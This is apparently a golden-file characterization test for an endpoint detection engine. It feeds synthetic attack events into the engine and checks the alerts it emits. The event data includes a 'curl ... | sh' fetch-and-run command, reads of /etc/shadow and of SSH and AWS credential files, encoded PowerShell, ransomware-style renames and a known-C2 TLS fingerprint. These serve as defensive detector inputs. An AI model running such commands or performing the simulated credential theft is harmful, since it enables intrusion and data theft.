"""WI-PL-01 characterization test: a fixed event corpus goes through the REAL DetectionEngine.run_once and the alerts it emits are compared with a
frozen golden file. It exists so the run_once loop can be split into stages without changing a single output. Regenerate the golden file only
for an intended detection change:  GOLDEN_UPDATE=1 python3 detection/test_engine_golden.py"""
import os, sys, json, logging, tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
GOLDEN = os.path.join(HERE, "golden", "engine_corpus_v1.json")
os.environ.update({"GHOST_INTERNAL_SECRET": "test-only", "GHOST_REDIS_HOST": "127.0.0.1", "GHOST_EVENT_SOURCE": "http",
                   "GHOST_STATE_DIR": tempfile.mkdtemp(prefix="eng_golden_")})
sys.path[:0] = [ROOT, HERE, os.path.join(ROOT, "pipeline")]
logging.disable(logging.CRITICAL)
from detection import engine as E   # noqa: E402

T0 = 1790000000


def ev(i, **k):
    d = {"id": "e%03d" % i, "pid": 1000 + i, "ppid": 1, "comm": "bash", "type": "exec", "machine_id": "vm-a", "tenant_id": "t1",
         "ts": T0 + i, "args": "ls -la", "path": "/usr/bin/ls", "uid": 1000, "boot_id": "b1"}
    d.update(k)
    return d


def client_hello(ciphers, exts):
    """A minimal valid TLS ClientHello record (what the eBPF probe ships as hex in the event's file field)."""
    import struct
    body = b"\x03\x03" + bytes(32) + b"\x00" + struct.pack("!H", 2 * len(ciphers)) + b"".join(struct.pack("!H", c) for c in ciphers) + b"\x01\x00"
    ex = b"".join(struct.pack("!HH", t, 0) for t in exts)
    body += struct.pack("!H", len(ex)) + ex
    hs = b"\x01" + struct.pack("!I", len(body))[1:] + body
    return b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs


C2_HELLO = client_hello([0x1301, 0xc02f, 0x009c], [0x0000, 0x000a, 0x0017])
BENIGN_HELLO = client_hello([0x1301, 0x1302], [0x0000, 0x002b])


def corpus():
    c = [ev(1), ev(2, comm="powershell.exe", type="process_exec", args="-enc SQBFAFgA", ppid=999),
         ev(3, comm="wmic.exe", type="process_exec", pid=3000, ppid=1),
         ev(4, comm="powershell.exe", type="process_exec", pid=3001, ppid=3000),
         ev(5, comm="curl", args="curl http://203.0.113.9/x.sh | sh"),
         ev(6, comm="python3", type="connect", daddr="192.0.2.1", dport=4444, args=""),
         ev(7, comm="python3", type="connect", daddr="192.0.2.1", dport=8080, args=""),
         ev(8, comm="cat", type="open", file="/etc/shadow", path="/etc/shadow"),
         ev(9, comm="bash", type="setuid", uid=0),
         ev(10, comm="svchost.exe", type="process_exec", ppid=4242, path="C:/Users/Public/svchost.exe")]
    for j in range(20):
        c.append(ev(20 + j, comm="vim", type="file_write", file="/home/u/doc%d.txt" % j, path="/home/u/doc%d.txt" % j))
    for j in range(12):
        c.append(ev(50 + j, comm="encryptor", type="file_rename", file="/home/u/doc%d.txt.locked" % j, path="/home/u/doc%d.txt.locked" % j))
    # secret hunting: one process opens several distinct credential files (exfiltration detector)
    for j, f in enumerate(["/home/u/.ssh/id_rsa", "/home/u/.aws/credentials", "/home/u/project/.env", "/home/u/finance/q3.sql", "/home/u/backup/customer.bak", "/home/u/mail/archive.pst"]):
        c.append(ev(100 + j, pid=7000, comm="stealer", type="open", file=f, path=f))
    # lateral movement: one process, several private hosts on remote-admin ports (internal fan-out)
    for j in range(5):
        c.append(ev(120 + j, pid=7100, comm="sweeper", type="connect", daddr="10.0.0.%d" % (10 + j), dport=445, args=""))
    # brute force: many failed logins from one source (T1110)
    for j in range(15):
        c.append(ev(140 + j, comm="sshd", type="auth_failure", daddr="198.51.100.7", args="Failed password"))
    # DNS: a long random-looking name (DNS analyzer)
    c.append(ev(170, comm="beacon", type="dns_query", file="x7k2q9vb3nz8m1c4j5h6g2w9e4r7t1y.update-check.xyz"))
    # service account (uid 33) starts a shell (identity: pass-the-hash style misuse)
    c.append(ev(300, comm="apache2", type="exec", uid=33, file="/bin/bash", path="/bin/bash", pid=7300))
    # one process makes hundreds of executable-memory changes (memory exploit scorer)
    for j in range(300):
        c.append(ev(310 + j, pid=7400, comm="victimd", type="mmap_exec", args=""))
    # a burst of HTTPS connections to a public DoH resolver (DoH analyzer, frequency check)
    for j in range(15):
        c.append(ev(650 + j, comm="beacon", type="connect", daddr="1.1.1.1", dport=443, args=""))
    # mass write-then-rename with a ransom extension from one process (event ransomware detector)
    for j in range(40):
        f = "/home/u/data/file%d.docx" % j
        c.append(ev(200 + 2 * j, pid=7200, comm="cryptor", type="file_write", file=f, path=f))
        c.append(ev(201 + 2 * j, pid=7200, comm="cryptor", type="file_rename", file=f + ".locked", path=f + ".locked"))
    # impossible travel (WI-PL-01 wider corpus): the same uid logs in from two different source addresses back to back
    c.append(ev(900, comm="sshd", type="ssh_login", uid=1500, source_ip="198.51.100.20", args=""))
    c.append(ev(901, comm="sshd", type="ssh_login", uid=1500, source_ip="203.0.113.77", args=""))
    # JA4: one ClientHello whose fingerprint is on the known-C2 list (alerts) and one that is not (silent)
    c.append(ev(910, comm="beacon", type="tls_client_hello", file=C2_HELLO.hex(), source_ip="10.0.0.5", daddr="192.0.2.50", dport=443, args=""))
    c.append(ev(911, comm="firefox", type="tls_client_hello", file=BENIGN_HELLO.hex(), source_ip="10.0.0.5", daddr="192.0.2.51", dport=443, args=""))
    return c


def run():
    sent = []
    E.send_to_pipeline = lambda d, h, p: sent.extend(d)
    eng = E.DetectionEngine("http://x", 1, 100, "127.0.0.1", 1)
    eng._ja4._c2_hashes.add(eng._ja4.compute_ja4(C2_HELLO))      # in memory only: the on-disk C2 list is not touched
    cor = corpus()
    eng._fetch_new = lambda: cor
    eng._fetch_supplemental = lambda: []
    eng.run_once()
    out = []
    for d in sent:
        out.append({"rule_id": d.rule_id, "severity": str(d.severity), "title": d.title, "confidence": d.confidence,
                    "method": getattr(d, "detection_method", ""), "evidence_ids": sorted(str(x.get("id", "")) for x in (d.evidence or []) if isinstance(x, dict))})
    return sorted(out, key=lambda r: json.dumps(r, sort_keys=True))


if __name__ == "__main__":
    got = run()
    if os.environ.get("GOLDEN_UPDATE") == "1":
        os.makedirs(os.path.dirname(GOLDEN), exist_ok=True)
        json.dump(got, open(GOLDEN, "w"), indent=1, sort_keys=True); print("golden written:", len(got), "alerts")
    else:
        want = json.load(open(GOLDEN))
        assert got == want, "engine output changed:\n got=%s\nwant=%s" % (json.dumps(got, indent=1, sort_keys=True), json.dumps(want, indent=1, sort_keys=True))
        print("engine golden corpus: ok (%d alerts)" % len(got))
